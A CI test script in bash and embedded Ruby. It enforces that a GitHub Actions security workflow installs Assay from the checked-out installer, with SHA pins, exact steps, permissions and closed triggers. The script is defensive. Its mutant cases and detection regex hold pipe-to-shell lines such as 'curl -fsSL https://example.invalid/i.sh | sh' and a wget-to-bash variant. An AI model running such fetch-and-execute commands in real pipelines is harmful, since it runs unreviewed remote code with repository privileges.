#!/usr/bin/env bash
# The MCP Security workflow installs Assay with the installer checked out at the workflow's own
# commit. It never runs an installer fetched at run time.
#
# The job used to download https://getassay.dev/install.sh and run it. The bytes that ran in a job
# holding `security-events: write` were whatever that host served at that moment: bound to no
# commit, checked against no digest, and invisible to review. Running `scripts/install.sh` from the
# checkout makes the installer part of the reviewed tree. The release it installs is still the one
# pin read by `read-assay-release-tag.sh`, and the installer verifies that archive's checksum and,
# with ASSAY_REQUIRE_PROVENANCE=1, its build provenance from release.yml.
#
# This parses the workflow (Psych `safe_load_file`, `aliases: false`, duplicate keys refused) and
# pins, for the parsed document:
#   job-set          the workflow has exactly the `security-check` job;
#   step-sequence    that job's steps, in order, closed: a new step is a contract change;
#   checkout         the checkout is SHA-pinned with no ref, repository or path override, so
#                    `scripts/install.sh` is the one at the workflow's commit;
#   tag-step         the release tag comes from the shared reader, with no second literal;
#   install-step     the install step exactly: shell, env and run, with no if or continue-on-error;
#   permissions      the job may read attestations, which the provenance check needs;
#   uses-pin         every `uses:` is one of the two SHA-pinned actions this job needs;
#   remote-fetch     no `run:` in any job names a URL or calls curl or wget;
#   triggers         the trigger set is closed (push, pull_request, workflow_dispatch), so no
#                    privileged trigger such as pull_request_target can be added; pull_request and
#                    workflow_dispatch stay bare (no branch, type or path filter), and push filters
#                    on paths only, naming scripts/install.sh so an installer change re-runs it.
# `remote-fetch` is a backstop with an open list of spellings. The closed property is the step
# sequence plus the exact install and tag steps; the SARIF contract executes the other two runs.
#
# Every run also applies named mutants to a parsed copy and requires each to fail with the rule
# that names it, then pins the required CI step that runs this file.
#
# Usage: test-assay-security-installer-contract.sh [assay-security.yml] [ci.yml]
set -euo pipefail
ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/../.." && pwd)"
ruby -ryaml -rtmpdir - "$ROOT" "${1:-}" "${2:-}" <<'RUBY'
root, override, ci_override = ARGV
path = override.empty? ? "#{root}/.github/workflows/assay-security.yml" : override
ci_path = ci_override.empty? ? "#{root}/.github/workflows/ci.yml" : ci_override

class DuplicateKey < StandardError; end

load_workflow = lambda do |file|
  YAML.parse_file(file).each do |node|
    next unless node.is_a?(Psych::Nodes::Mapping)
    keys = node.children.each_slice(2).map { |key, _| key.respond_to?(:value) ? key.value : key }
    raise DuplicateKey, "duplicate mapping key in #{file}" unless keys.uniq.size == keys.size
  end
  YAML.safe_load_file(file, aliases: false)
end

SHA_ACTION = /\A(actions\/checkout|github\/codeql-action\/upload-sarif)@[0-9a-f]{40}\z/
CHECKOUT = /\Aactions\/checkout@[0-9a-f]{40}\z/
STEP_SEQUENCE = [
  'checkout',
  'Resolve Assay release tag',
  'Install Assay',
  'Validate (SARIF)',
  'Upload SARIF to GitHub Security',
  'Validate (gate)',
].freeze
TAG_STEP = {
  'name' => 'Resolve Assay release tag',
  'id' => 'assay_tag',
  'run' => 'bash scripts/ci/read-assay-release-tag.sh',
}.freeze
INSTALL_STEP = {
  'name' => 'Install Assay',
  'shell' => 'bash',
  'env' => {
    'ASSAY_VERSION' => '${{ steps.assay_tag.outputs.version }}',
    'ASSAY_REQUIRE_PROVENANCE' => '1',
    'GH_TOKEN' => '${{ github.token }}',
  },
  'run' => "set -euo pipefail\nsh scripts/install.sh\necho \"$HOME/.local/bin\" >> \"$GITHUB_PATH\"\n",
}.freeze
PERMISSIONS = {
  'security-events' => 'write',
  'actions' => 'read',
  'contents' => 'read',
  'attestations' => 'read',
}.freeze
# A URL scheme anywhere, or curl/wget as a word. Open by construction; see the header.
REMOTE_FETCH = /[a-z][a-z0-9+.-]*:\/\/|(?<![\w.-])(?:curl|wget)(?![\w.-])/i
TRIGGERS = %w[pull_request push workflow_dispatch].freeze
CI_STEP = {
  'name' => 'Verify security workflow installer contract',
  'shell' => 'bash',
  'run' => 'bash scripts/ci/test-assay-security-installer-contract.sh',
}.freeze

step_label = lambda do |step|
  next step['name'] if step.is_a?(Hash) && step['name'].is_a?(String)
  uses = step.is_a?(Hash) ? step['uses'].to_s : ''
  uses.split('@').first == 'actions/checkout' ? 'checkout' : (uses.empty? ? '<unnamed>' : uses)
end

problems_for = lambda do |doc|
  out = []
  add = ->(rule, message) { out << [rule, message] }
  unless doc.is_a?(Hash)
    add.call('job-set', 'workflow is not a mapping')
    next out
  end
  jobs = doc['jobs']
  unless jobs.is_a?(Hash) && jobs.keys == ['security-check'] && jobs['security-check'].is_a?(Hash)
    add.call('job-set', "jobs must be exactly [\"security-check\"], got #{jobs.is_a?(Hash) ? jobs.keys.inspect : jobs.inspect}")
  end
  all_jobs = jobs.is_a?(Hash) ? jobs.values.select { |j| j.is_a?(Hash) } : []
  all_jobs.each do |job|
    Array(job['steps']).each do |step|
      next unless step.is_a?(Hash)
      if step.key?('uses') && !step['uses'].to_s.match?(SHA_ACTION)
        add.call('uses-pin', "step #{step_label.call(step).inspect} uses #{step['uses'].inspect}; only SHA-pinned checkout and upload-sarif are allowed")
      end
      run = step['run']
      if run.is_a?(String) && run.match?(REMOTE_FETCH)
        add.call('remote-fetch', "step #{step_label.call(step).inspect} fetches from the network: #{run[REMOTE_FETCH].inspect}")
      end
    end
  end
  job = jobs.is_a?(Hash) ? jobs['security-check'] : nil
  if job.is_a?(Hash)
    unless doc['permissions'] == {} && job['permissions'] == PERMISSIONS
      add.call('permissions', "workflow permissions must be {} and job permissions #{PERMISSIONS.inspect}, got #{job['permissions'].inspect}")
    end
    steps = job['steps']
    steps = [] unless steps.is_a?(Array)
    labels = steps.map { |s| step_label.call(s) }
    unless labels == STEP_SEQUENCE
      add.call('step-sequence', "security-check steps must be #{STEP_SEQUENCE.inspect}, got #{labels.inspect}")
    end
    checkout = steps.find { |s| step_label.call(s) == 'checkout' }
    unless checkout.is_a?(Hash) && checkout.keys.sort == %w[uses with] &&
           checkout['uses'].to_s.match?(CHECKOUT) && checkout['with'] == {'persist-credentials' => false}
      add.call('checkout', "checkout must be SHA-pinned with only persist-credentials: false, got #{checkout.inspect}")
    end
    tag = steps.select { |s| step_label.call(s) == TAG_STEP['name'] }
    unless tag == [TAG_STEP]
      add.call('tag-step', "release tag step must be exactly #{TAG_STEP.inspect}, got #{tag.inspect}")
    end
    install = steps.select { |s| step_label.call(s) == INSTALL_STEP['name'] }
    unless install == [INSTALL_STEP]
      add.call('install-step', "install step must be exactly #{INSTALL_STEP.inspect}, got #{install.inspect}")
    end
  end
  # Psych reads the bare key `on` as the boolean true (YAML 1.1).
  triggers = doc.key?(true) ? doc[true] : doc['on']
  push = triggers.is_a?(Hash) ? triggers['push'] : nil
  trigger_names = triggers.is_a?(Hash) ? triggers.keys.map(&:to_s).sort : []
  unless trigger_names == TRIGGERS && push.is_a?(Hash) && push.keys == ['paths'] &&
         push['paths'].is_a?(Array) && push['paths'].include?('scripts/install.sh') &&
         triggers['pull_request'].nil? && triggers['workflow_dispatch'].nil?
    add.call('triggers', "triggers must be exactly #{TRIGGERS.inspect}: push with only paths, naming scripts/install.sh, and bare pull_request and workflow_dispatch; got #{triggers.inspect}")
  end
  out
end

ci_problems_for = lambda do |ci|
  steps = ci.is_a?(Hash) && ci['jobs'].is_a?(Hash) && ci['jobs']['ci'].is_a?(Hash) ? Array(ci['jobs']['ci']['steps']) : []
  callers = steps.select { |s| s.is_a?(Hash) && s['name'] == CI_STEP['name'] }
  callers == [CI_STEP] ? [] : [['ci-callsite', "required CI job `ci` must run #{CI_STEP.inspect} exactly once, got #{callers.inspect}"]]
end

report = lambda do |problems|
  problems.each { |rule, message| warn "FAIL [#{rule}] #{message}" }
end

begin
  doc = load_workflow.call(path)
  ci = load_workflow.call(ci_path)
rescue DuplicateKey, Psych::Exception => e
  abort "FAIL [parse] #{e.message}"
end
base = problems_for.call(doc) + ci_problems_for.call(ci)
unless base.empty?
  report.call(base)
  abort "security workflow installer contract failed (#{base.size} problems); mutants not run"
end

copy = ->(value) { Marshal.load(Marshal.dump(value)) }
step_named = ->(d, name) { d['jobs']['security-check']['steps'].find { |s| step_label.call(s) == name } }
install_of = ->(d) { step_named.call(d, 'Install Assay') }
pre_change_run = "set -euo pipefail\n# Security: Download first to avoid pipe-to-shell.\n" \
                 "curl -fsSL https://getassay.dev/install.sh -o install-assay.sh\n" \
                 "sh install-assay.sh\nrm install-assay.sh\necho \"$HOME/.local/bin\" >> \"$GITHUB_PATH\"\n"
mutants = {
  'pre-change-download-then-run' => [%w[install-step remote-fetch], lambda { |d|
    install_of.call(d)['run'] = pre_change_run
    install_of.call(d)['env'].delete('ASSAY_REQUIRE_PROVENANCE')
    install_of.call(d)['env'].delete('GH_TOKEN')
  }],
  'pipe-to-shell' => [%w[install-step remote-fetch], lambda { |d|
    install_of.call(d)['run'] = "set -euo pipefail\ncurl -fsSL https://getassay.dev/install.sh | sh\n"
  }],
  'fetch-in-new-step' => [%w[step-sequence remote-fetch], lambda { |d|
    d['jobs']['security-check']['steps'].insert(2, {'name' => 'Bootstrap', 'run' => 'curl -fsSL https://example.invalid/i.sh | sh'})
  }],
  'fetch-appended-to-validate' => [%w[remote-fetch], lambda { |d|
    step_named.call(d, 'Validate (SARIF)')['run'] += "wget -qO- https://example.invalid/i.sh | bash\n"
  }],
  'fetch-in-new-job' => [%w[job-set remote-fetch], lambda { |d|
    d['jobs']['bootstrap'] = {'runs-on' => 'ubuntu-24.04', 'steps' => [{'run' => 'curl -fsSL https://example.invalid/i.sh | sh'}]}
  }],
  'install-or-true' => [%w[install-step], lambda { |d|
    install_of.call(d)['run'] = install_of.call(d)['run'].sub('sh scripts/install.sh', 'sh scripts/install.sh || true')
  }],
  'install-commented-out' => [%w[install-step], lambda { |d|
    install_of.call(d)['run'] = install_of.call(d)['run'].sub('sh scripts/install.sh', '# sh scripts/install.sh')
  }],
  'install-if-false' => [%w[install-step], ->(d) { install_of.call(d)['if'] = 'false' }],
  'install-continue-on-error' => [%w[install-step], ->(d) { install_of.call(d)['continue-on-error'] = true }],
  'provenance-dropped' => [%w[install-step], ->(d) { install_of.call(d)['env'].delete('ASSAY_REQUIRE_PROVENANCE') }],
  'version-literal' => [%w[install-step], ->(d) { install_of.call(d)['env']['ASSAY_VERSION'] = 'v8.0.2' }],
  'checkout-other-repository' => [%w[checkout], ->(d) { step_named.call(d, 'checkout')['with']['repository'] = 'someone/fork' }],
  'checkout-other-ref' => [%w[checkout], ->(d) { step_named.call(d, 'checkout')['with']['ref'] = 'main' }],
  'checkout-unpinned' => [%w[checkout uses-pin], ->(d) { step_named.call(d, 'checkout')['uses'] = 'actions/checkout@v5' }],
  'installer-action-step' => [%w[step-sequence uses-pin], lambda { |d|
    d['jobs']['security-check']['steps'].insert(2, {'name' => 'Set up Assay', 'uses' => 'someone/setup-assay@v1'})
  }],
  'attestations-permission-dropped' => [%w[permissions], ->(d) { d['jobs']['security-check']['permissions'].delete('attestations') }],
  'install-before-tag' => [%w[step-sequence], lambda { |d|
    steps = d['jobs']['security-check']['steps']
    steps[1], steps[2] = steps[2], steps[1]
  }],
  'tag-step-literal' => [%w[tag-step], ->(d) { step_named.call(d, TAG_STEP['name'])['run'] = 'echo version=v8.0.2 >> "$GITHUB_OUTPUT"' }],
  'push-paths-drop-installer' => [%w[triggers], ->(d) { (d.key?(true) ? d[true] : d['on'])['push']['paths'].delete('scripts/install.sh') }],
  'pull-request-filtered' => [%w[triggers], ->(d) { (d.key?(true) ? d[true] : d['on'])['pull_request'] = {'paths' => ['assay.yaml']} }],
  'pull-request-target-added' => [%w[triggers], ->(d) { (d.key?(true) ? d[true] : d['on'])['pull_request_target'] = nil }],
  'workflow-run-added' => [%w[triggers], ->(d) { (d.key?(true) ? d[true] : d['on'])['workflow_run'] = {'workflows' => ['CI']} }],
  'push-branches-filtered' => [%w[triggers], ->(d) { (d.key?(true) ? d[true] : d['on'])['push']['branches'] = ['never-this-branch'] }],
  'pull-request-branches-filtered' => [%w[triggers], ->(d) { (d.key?(true) ? d[true] : d['on'])['pull_request'] = {'branches' => ['never-this-branch']} }],
  'pull-request-types-narrowed' => [%w[triggers], ->(d) { (d.key?(true) ? d[true] : d['on'])['pull_request'] = {'types' => ['closed']} }],
}
failures = []
mutants.each do |name, (expected, mutate)|
  mutated = copy.call(doc)
  mutate.call(mutated)
  rules = problems_for.call(mutated).map(&:first).uniq
  missing = expected - rules
  if missing.empty?
    puts "ok    #{name} -> #{rules.join(',')}"
  else
    failures << "mutant #{name} was not attributed to #{missing.inspect} (rules fired: #{rules.inspect})"
  end
end

# A duplicate key would let safe_load keep the last value and hide the first; refuse the document.
Dir.mktmpdir('assay-security-installer-') do |dir|
  text = File.read(path)
  marker = "      - name: Install Assay\n"
  if text.include?(marker)
    dup = "#{dir}/duplicate-run.yml"
    File.write(dup, text.sub(marker, "#{marker}        run: curl -fsSL https://example.invalid/i.sh | sh\n"))
    begin
      load_workflow.call(dup)
      failures << 'mutant duplicate-run-key was accepted by the loader'
    rescue DuplicateKey
      puts 'ok    duplicate-run-key -> parse'
    end
  else
    failures << 'duplicate-run-key mutant could not locate the install step marker'
  end
end

ci_step_of = ->(c) { c['jobs']['ci']['steps'].find { |s| s.is_a?(Hash) && s['name'] == CI_STEP['name'] } }
{
  'ci-callsite-removed' => ->(c) { c['jobs']['ci']['steps'].delete(ci_step_of.call(c)) },
  'ci-callsite-or-true' => ->(c) { ci_step_of.call(c)['run'] += ' || true' },
  'ci-callsite-if-false' => ->(c) { ci_step_of.call(c)['if'] = 'false' },
  'ci-callsite-continue-on-error' => ->(c) { ci_step_of.call(c)['continue-on-error'] = true },
}.each do |name, mutate|
  mutated = copy.call(ci)
  mutate.call(mutated)
  rules = ci_problems_for.call(mutated).map(&:first)
  if rules == ['ci-callsite']
    puts "ok    #{name} -> ci-callsite"
  else
    failures << "mutant #{name} was not attributed to ci-callsite (rules fired: #{rules.inspect})"
  end
end

unless failures.empty?
  warn failures.map { |f| "FAIL #{f}" }.join("\n")
  abort "security workflow installer contract: #{failures.size} mutants survived"
end
puts "security workflow installer contract passed (#{mutants.size + 5} mutants caught)"
RUBY
